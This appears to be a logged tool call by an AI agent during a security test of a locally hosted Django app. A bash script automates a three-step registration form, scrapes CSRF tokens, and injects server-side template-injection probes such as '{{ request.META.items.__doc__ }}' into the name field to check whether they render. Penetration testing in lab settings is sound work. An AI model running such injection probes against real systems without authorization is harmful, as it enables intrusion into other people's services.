# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 B=http://127.0.0.1:32965\nflow() {\n NAME=\"$1\"; TAG=\"$2\"; J=/tmp/p_$TAG.txt; rm -f $J\n H1=$(curl -s -c $J $B/accounts/register/step1/); T1=$(echo \"$H1\" | grep -o 'name=\"csrfmiddlewaretoken\" value=\"[^\"]*' | sed 's/.*value=\"//')\n curl -s -o /dev/null -b $J -c $J -X POST $B/accounts/register/step1/ --data-urlencode \"csrfmiddlewaretoken=$T1\" --data-urlencode \"name=$NAME\" --data-urlencode 'password=Passw0rd12345'\n H2=$(curl -s -b $J -c $J $B/accounts/register/step2/); T2=$(echo \"$H2\" | grep -o 'name=\"csrfmiddlewaretoken\" value=\"[^\"]*' | sed 's/.*value=\"//')\n curl -s -o /dev/null -b $J -c $J -X POST $B/accounts/register/step2/ --data-urlencode \"csrfmiddlewaretoken=$T2\" --data-urlencode 'email=c@example.com'\n S3=$(curl -s -o /tmp/p3_$TAG.html -w '%{http_code}' -b $J -c $J $B/accounts/register/step3/)\n LINE=$(grep -o 'alert(\"Hello.*' /tmp/p3_$TAG.html | head -1 | cut -c1-160)\n echo \"[$TAG] $NAME =\u003e $S3 :: $LINE\"\n}\nflow '{{ request.META._x }}' a1\nflow '{{ request.META.items.__doc__ }}' a2\nflow '{{ request.__str__ }}' a3","timeout":80},"identifier":"underscore_decisive"}
```

